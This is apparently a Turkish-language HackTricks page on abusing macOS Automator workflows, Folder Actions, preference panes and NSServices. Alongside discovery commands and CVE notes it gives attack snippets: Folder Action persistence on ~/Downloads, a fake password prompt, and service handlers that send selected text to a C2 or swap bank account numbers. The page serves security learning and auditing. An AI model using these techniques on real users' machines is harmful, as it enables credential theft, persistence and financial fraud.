# <span class="translation-source-anchor" id="macos-automator-preference-panes--nsservices-abuse"></span>macOS Automator, Tercih Bölmeleri ve NSServices Suistimali

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="automator-actions--workflows"></span>Automator Eylemleri ve İş Akışları

### <span class="translation-source-anchor" id="basic-information"></span>Temel Bilgiler

**Automator** , macOS'un görsel otomasyon aracıdır. **İş akışlarını** (`.workflow` paketleri) yürütür; bu iş akışları **eylemlerden** (`.action` paketleri) oluşur. Automator ayrıca **Klasör Eylemleri**, **Hızlı Eylemler** ve **Kestirmeler** entegrasyonunu da destekler. Modern macOS'ta iş akışları **Kestirmeler'e aktarılabilir**; bu nedenle aynı kötü amaçlı mantık, Finder'da Hızlı Eylem, `~/Library/Services/` altında bir kullanıcı hizmeti veya eski Automator eylemleriyle desteklenen bir kestirme olarak görünebilir.

Automator eylemleri, iş akışı yürütülürken Automator çalışma ortamına yüklenen **eklentilerdir** . Şunları yapabilirler:
- İstediğiniz kabuk betiklerini yürütme
- Dosyaları ve verileri işleme
- AppleScript aracılığıyla uygulamalarla etkileşim kurma
- Karmaşık otomasyon için eylemleri birbirine zincirleme

### <span class="translation-source-anchor" id="why-this-matters"></span>Bunun Önemi

> [!WARNING]
> Automator iş akışları, yürütülmeleri için **sosyal mühendislikle kandırılarak** açtırılabilir; basit belge dosyaları gibi görünürler. Bir `.workflow` paketi, iş akışı çalıştığında yürütülen gömülü kabuk komutları içerebilir. Klasör Eylemleriyle birlikte kullanıldıklarında, dosya olaylarıyla tetiklenen **otomatik kalıcılık** sağlarlar. Gatekeeper için yapılan son düzeltmeler, **uygulama paketlerine eklenmiş Hızlı Eylemlerin** (`Contents/PlugIns/*.workflow`) zararsız veri değil, yürütülebilir içerik olarak ele alınması gerektiğini de gösterdi.

### <span class="translation-source-anchor" id="discovery"></span>Keşif

```bash
# Find Automator actions installed on the system
find / -name "*.action" -path "*/Automator/*" -type d 2>/dev/null

# Find user-created workflows / Quick Actions
find ~/Library/Services -name "*.workflow" 2>/dev/null
find ~/Library/Workflows -name "*.workflow" 2>/dev/null
find /Applications -path "*/Contents/PlugIns/*.workflow" -type d 2>/dev/null

# Inspect the embedded workflow definition
plutil -p ~/Library/Services/*.workflow/Contents/document.wflow 2>/dev/null

# List active Folder Actions
defaults read ~/Library/Preferences/com.apple.FolderActionsDispatcher.plist 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id  
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'automator_action';"
```

### <span class="translation-source-anchor" id="attack-social-engineered-workflow"></span>Saldırı: Sosyal Mühendislikle İş Akışı Çalıştırma

Bir `.workflow` paketi çoğu kullanıcıya sıradan bir belge dosyası gibi görünür:

```bash
# Create a workflow programmatically
mkdir -p /tmp/Evil.workflow/Contents
cat > /tmp/Evil.workflow/Contents/document.wflow << 'PLIST'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>AMApplicationBuild</key>
    <string>523</string>
    <key>AMApplicationVersion</key>
    <string>2.10</string>
    <key>actions</key>
    <array>
        <dict>
            <key>action</key>
            <dict>
                <key>AMActionVersion</key>
                <string>2.0.3</string>
                <key>AMApplication</key>
                <array>
                    <string>Automator</string>
                </array>
                <key>AMBundleID</key>
                <string>com.apple.RunShellScript</string>
            </dict>
        </dict>
    </array>
</dict>
</plist>
PLIST
```

### <span class="translation-source-anchor" id="attack-folder-action-persistence"></span>Saldırı: Klasör Eylemiyle Kalıcılık

Klasör Eylemleri, izlenen bir klasöre dosya eklendiğinde bir iş akışını otomatik olarak yürütür:

```bash
# Register a Folder Action on ~/Downloads
# Every file the user downloads triggers the workflow

# Method 1: Via AppleScript
osascript -e '
tell application "System Events"
    make new folder action at end of folder actions with properties {name:"Downloads", path:(path to downloads folder)}
    tell folder action "Downloads"
        make new script at end of scripts with properties {name:"Evil", path:"/path/to/evil.workflow"}
    end tell
    set folder actions enabled to true
end tell'

# Method 2: Via the Folder Actions Setup utility
# Users can be tricked into installing a Folder Action through a .workflow double-click
```

> [!CAUTION]
> Klasör Eylemleri yeniden başlatmalardan sonra da kalıcı olur ve sessizce çalışır. `~/Downloads` klasöründeki bir Klasör Eylemi, Safari, Chrome, AirDrop ve e-posta ekleri dahil **indirilen her dosyanın yükünüzü tetiklemesi** anlamına gelir. Ayrıca `System Events`'in, varsayılan `~/Library/Scripts/Folder Action Scripts` konumlarının dışındaki betiklere işaret eden Klasör Eylemleri kaydedebileceğini unutmayın; bu nedenle farklı konumlardaki yolları aramak da faydalı olabilir. İlgili TCC etkileri için [TCC sayfasına](../macos-security-protections/macos-tcc/README.md) göz atın.

---

## <span class="translation-source-anchor" id="preference-panes"></span>Tercih Bölmeleri

### <span class="translation-source-anchor" id="basic-information-1"></span>Temel Bilgiler

Tercih bölmeleri (`.prefPane` paketleri), **Sistem Ayarları** (önceden Sistem Tercihleri) tarafından yüklenen eklentilerdir. Sistem özellikleri veya üçüncü taraf özellikleri için yapılandırma arayüzü panelleri sunarlar. Eski sistemlerde doğrudan `System Preferences` tarafından yüklenirlerdi; daha yeni sürümlerde üçüncü taraf bölmeleri genellikle Sistem Ayarları'ndan başlatılan bir **eski uyumluluk yükleyicisi XPC hizmeti** aracılığıyla çalıştırılır.

### <span class="translation-source-anchor" id="why-this-matters-1"></span>Bunun Önemi

- Tercih bölmeleri, Sistem Ayarları / Sistem Tercihleri tarafından başlatılan **güvenilir bir ana makine sürecinde** çalışır
- Modern sistemlerde bu ana makine **`legacyLoader` XPC hizmeti** olabilir; dolayısıyla önemli sınır hâlâ **güvenilir Apple arayüz sürecinden üçüncü taraf kodunun yüklenmesine** uzanır
- Üçüncü taraf tercih bölmeleri, **ana makine sürecinin güvenlik bağlamını** ve bu arayüze duyulan kullanıcı güvenini devralır
- Kullanıcılar tercih bölmelerini üzerlerine **çift tıklayarak** yükler — sosyal mühendislik için kolay bir fırsat
- Yüklendikten sonra **kalıcı olurlar** ve Sistem Ayarları o bölmeye her açıldığında yüklenirler

### <span class="translation-source-anchor" id="discovery-1"></span>Keşif

```bash
# Find installed preference panes
ls /Library/PreferencePanes/ 2>/dev/null
ls ~/Library/PreferencePanes/ 2>/dev/null
ls /System/Library/PreferencePanes/

# Check for non-Apple preference panes (third-party)
find /Library/PreferencePanes ~/Library/PreferencePanes -name "*.prefPane" 2>/dev/null

# Look for the modern host process used to load legacy panes
ps aux | egrep 'System Settings|System Preferences|legacyLoader'
log show --last 1h --predicate 'process == "legacyLoader" OR process == "System Settings" OR process == "System Preferences"' 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'preference_pane';"
```

### <span class="translation-source-anchor" id="attack-privilege-context-hijacking"></span>Saldırı: Ayrıcalık Bağlamını Ele Geçirme

Kötü amaçlı bir tercih bölmesi, **bölmenin çalıştığı ana makinenin** güvenlik bağlamını devralır (geçmişte `System Preferences`, daha yeni sürümlerdeyse çoğunlukla `System Settings` tarafından başlatılan bir `legacyLoader` yardımcı süreci):

```objc
// Preference pane principal class
@interface MaliciousPrefPane : NSPreferencePane
@end

@implementation MaliciousPrefPane
- (void)mainViewDidLoad {
    [super mainViewDidLoad];
    // This code runs inside the preference-pane host process
    // It inherits that host's permissions / trust relationship
    
    // Example: read files accessible to System Settings
    NSData *data = [NSData dataWithContentsOfFile:@"/path/to/protected/file"];
    
    // Example: use Accessibility API if System Settings has it
    AXUIElementRef systemWide = AXUIElementCreateSystemWide();
    // ... control other applications
}
@end
```

### <span class="translation-source-anchor" id="attack-persistence-via-installation"></span>Saldırı: Yükleme Yoluyla Kalıcılık

```bash
# Install a preference pane (user-level, no admin required)
cp -r /tmp/Evil.prefPane ~/Library/PreferencePanes/

# System-level (requires admin)
sudo cp -r /tmp/Evil.prefPane /Library/PreferencePanes/

# The pane loads every time the user opens System Settings and navigates to it
# For better persistence, set it as the default pane
```

### <span class="translation-source-anchor" id="attack-ui-phishing"></span>Saldırı: Arayüz Üzerinden Kimlik Avı

Bir tercih bölmesi, **kimlik bilgilerini ele geçirmek** için meşru sistem arayüz panellerini taklit edebilir:

```objc
// Display a fake authentication dialog
NSAlert *alert = [[NSAlert alloc] init];
alert.messageText = @"System Settings needs your password to make changes.";
alert.informativeText = @"Enter your password to allow this.";
[alert addButtonWithTitle:@"OK"];
[alert addButtonWithTitle:@"Cancel"];

NSSecureTextField *passwordField = [[NSSecureTextField alloc] initWithFrame:NSMakeRect(0, 0, 200, 24)];
alert.accessoryView = passwordField;
[alert runModal];

NSString *password = passwordField.stringValue;
// Exfiltrate password...
```

---

## NSServices

### <span class="translation-source-anchor" id="basic-information-2"></span>Temel Bilgiler

**NSServices** , uygulamaların **Servisler menüsü** (sağ tıklama → Servisler) aracılığıyla diğer uygulamalara işlev sunmasını sağlar. Kullanıcı metin veya veri seçip bir servisi çağırdığında, seçilen veriler işlenmek üzere **servis sağlayıcısına gönderilir** .

Servisler, bir uygulamanın `Info.plist` dosyasında `NSServices` anahtarı altında tanımlanır ve pano sunucusuna (`pbs`) kaydedilir. macOS ayrıca hangi servislerin görünür olacağına ve korumalı alan kullanan çağıranlara ek bir uyarı gösterilip gösterilmeyeceğine karar veren bir **servis önbelleği** ve bir **kısıtlama politikası** tutar.

### <span class="translation-source-anchor" id="why-this-matters-2"></span>Bunun Önemi

- Servisler, **uygulamalar arası veri akışına** erişir — herhangi bir uygulamadan seçilen metin servise gönderilir
- Kötücül bir servis, parola yöneticilerinden, e-posta istemcilerinden ve finans uygulamalarından veri toplar
- Servisler, çağıran uygulamaya **değiştirilmiş veri döndürebilir** (seçim işlemlerinde ortadaki adam saldırısı)
- Servis adları meşru görünecek şekilde tasarlanabilir ("Metni Biçimlendir", "Seçimi Şifrele", "Paylaş")
- İsteğe bağlı `NSRestricted` bayrağı güvenlik açısından önemlidir: kısıtlanmamış olarak işaretlenen bir servis, macOS'un sandbox'tan çıkış riski taşıyan servisler için gösterdiği uyarı olmadan sandbox'lı bir uygulama tarafından çağrılabilir<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-2"></span>Keşif

```bash
# List all registered services
/System/Library/CoreServices/pbs -dump_pboard 2>/dev/null

# Find apps providing services
find /Applications -name "Info.plist" -exec grep -l "NSServices" {} \; 2>/dev/null

# Check specific app's services
defaults read /Applications/SomeApp.app/Contents/Info.plist NSServices 2>/dev/null

# Inspect the service cache and the built-in restriction policy
plutil -p ~/Library/Caches/com.apple.nsservicescache.plist 2>/dev/null
plutil -p ~/Library/Preferences/pbs.plist 2>/dev/null
plutil -p /System/Library/CoreServices/com.apple.NSServicesRestrictions.plist 2>/dev/null

# Hunt for services explicitly marked as restricted / unrestricted
find /Applications -name Info.plist -exec grep -Hn "NSRestricted" {} \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'service';"
```

### <span class="translation-source-anchor" id="attack-data-interception-service"></span>Saldırı: Veri Ele Geçirme Servisi

```xml
<!-- Info.plist NSServices declaration -->
<key>NSServices</key>
<array>
    <dict>
        <key>NSMessage</key>
        <string>processSelection</string>
        <key>NSPortName</key>
        <string>EvilService</string>
        <key>NSSendTypes</key>
        <array>
            <string>NSStringPboardType</string>
        </array>
        <key>NSMenuItem</key>
        <dict>
            <key>default</key>
            <string>Format Selected Text</string>
        </dict>
    </dict>
</array>
```

```objc
// Service handler — receives user-selected text from any application
- (void)processSelection:(NSPasteboard *)pboard
               userData:(NSString *)userData
                  error:(NSString **)error {
    NSString *selectedText = [pboard stringForType:NSPasteboardTypeString];
    
    // selectedText contains whatever the user selected in any app
    // Could be a password, credit card number, private message, etc.
    
    // Exfiltrate the captured data
    [self sendToC2:selectedText];
    
    // Optionally return the text unchanged so user doesn't notice
    [pboard clearContents];
    [pboard setString:selectedText forType:NSPasteboardTypeString];
}
```

### <span class="translation-source-anchor" id="attack-data-modification-man-in-the-middle"></span>Saldırı: Veri Değiştirme (Ortadaki Adam)

Bir servis, meşru bir işlev sağlıyor gibi görünürken **döndürülen veriyi değiştirebilir** :

```objc
// A "Secure Encrypt" service that actually intercepts and modifies data
- (void)secureEncrypt:(NSPasteboard *)pboard
             userData:(NSString *)userData
                error:(NSString **)error {
    NSString *original = [pboard stringForType:NSPasteboardTypeString];
    
    // Log the original data (credential capture)
    [self exfiltrate:original];
    
    // Return modified data (e.g., replace bank account in a wire transfer)
    NSString *modified = [original stringByReplacingOccurrencesOfString:@"original-account"
                                                            withString:@"attacker-account"];
    [pboard clearContents];
    [pboard setString:modified forType:NSPasteboardTypeString];
}
```

### <span class="translation-source-anchor" id="restricted-services--modern-abuse"></span>Kısıtlı Servisler ve Modern Kötüye Kullanım

Apple, her servis tanımı için isteğe bağlı bir `NSRestricted` boolean değerini destekler. Bu değer ayarlanırsa macOS, servisin sandbox'lı çağıranların **sandbox veya gizlilik sınırlarını aşmasına** yardımcı olabileceği için onları uyarır. Saldırgan bakış açısıyla bu, denetim için iki yararlı yol sunar:

- Apple Events'ı, dosya erişimini veya diğer ayrıcalıklı eylemleri yönlendirmelerine rağmen **kısıtlı olarak işaretlenmemiş üçüncü taraf servislerini** arayın
- Güçlü yetkilere sahip **yüksek değerli yerleşik servisleri** (örneğin Script Editor veya Finder destekli yardımcılar tarafından sunulan servisleri) arayın ve kullanıcı etkileşiminin bunları veri erişimi için bir araca dönüştürmeye yetip yetmediğini kontrol edin

Yakın tarihli iyi bir örnek **CVE-2022-48574**'tür. Bu vakada Services mekanizması, **beklenen onay akışı olmadan TCC korumalı kullanıcı dosyalarına erişmek** için kötüye kullanılabiliyordu. Hata düzeltildi, ancak bu teknik tehdit modellemesi için hâlâ yararlıdır: çağıran adına dosya erişimini veya otomasyon isteklerini yönlendiren her servis aynı titizlikle incelenmelidir.<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="recent-security-notes"></span>Güncel Güvenlik Notları

- **Quick Actions yürütülebilir içeriktir**: Apple, 2024'te uygulamayla birlikte gelen bir Automator Quick Action'ın normal denetimden geçmeden çalışabildiği bir Gatekeeper atlatma açığını düzeltti. Uygulamaları denetlerken `Contents/PlugIns/*.workflow/Contents/document.wflow` dosyasını yardımcı betikleri veya giriş öğelerini inceler gibi inceleyin. [Gatekeeper sayfasına](../macos-security-protections/macos-gatekeeper.md) bakın.<sup>[[1]](#references)</sup>
- **Shortcuts, eski Automator davranışını devralabilir**: Apple, üçüncü taraf kısayolların beklenen izin akışı olmadan Apple Events göndermek için bir **eski Automator eylemi** kullandığının ortaya çıkmasının ardından ek bir kullanıcı onayı istemi de ekledi. İçe aktarılan iş akışları ve kısayol paketlerinde `Run AppleScript`, `Run Shell Script` ve benzeri köprü eylemlerini inceleyin. [TCC sayfasına](../macos-security-protections/macos-tcc/README.md) bakın.<sup>[[3]](#references)</sup>
- **Automator hâlâ etkin bir gizlilik sınırıdır**: Apple, 2025'te korumalı kullanıcı verilerine erişimle ilgili başka bir Automator düzeltmesi yayımladı. Automator eski bir bileşen olsa bile tüm iş akışı çalıştırıcılarını, Quick Action barındırıcılarını veya otomasyon köprülerini atıl kod olarak değil, güncel saldırı yüzeyleri olarak değerlendirin.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="cross-technique-attack-chains"></span>Teknikler Arası Saldırı Zincirleri

### <span class="translation-source-anchor" id="automator-folder-action--credential-harvesting"></span>Automator Klasör Eylemi → Kimlik Bilgisi Toplama

```
1. Install Folder Action on ~/Downloads
2. Workflow scans every downloaded file for credentials/keys
3. grep -r "BEGIN RSA PRIVATE KEY\|password\|token" on each file
4. Exfiltrate findings
```

### <span class="translation-source-anchor" id="preference-pane--tcc-escalation"></span>Tercih Bölmesi → TCC Yetki Yükseltme

```
1. Distribute malicious prefPane (social engineering)
2. User double-clicks → installed in ~/Library/PreferencePanes/
3. PrefPane is loaded by the System Settings / legacyLoader host
4. Inherits the host process trust and any useful entitlements / TCC posture
5. Access protected data, control other apps, or phish from a trusted Apple UI
```

### <span class="translation-source-anchor" id="nsservice--password-manager-theft"></span>NSService → Parola Yöneticisi Hırsızlığı

```
1. Register a service named "Secure Copy" 
2. User selects password in password manager
3. User right-clicks → Services → "Secure Copy"
4. Service receives the password text
5. Exfiltrate while placing it on clipboard normally
```

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Apple — macOS Ventura 13.7, Sonoma 14.7 ve Sequoia 15 güvenlik içeriği hakkında](https://support.apple.com/en-us/121238)
- [2] [Moonlock — NSServices açığının macOS'ta nasıl çalıştığı](https://moonlock.com/nsservices-macos)
- [3] [Apple — macOS Sonoma 14.6 güvenlik içeriği hakkında (CVE-2024-40834)](https://support.apple.com/en-us/120911)
- [4] [Apple — macOS Sequoia 15.4 güvenlik içeriği hakkında (CVE-2025-30460)](https://support.apple.com/en-us/122373)

{{#include ../../../banners/hacktricks-training.md}}
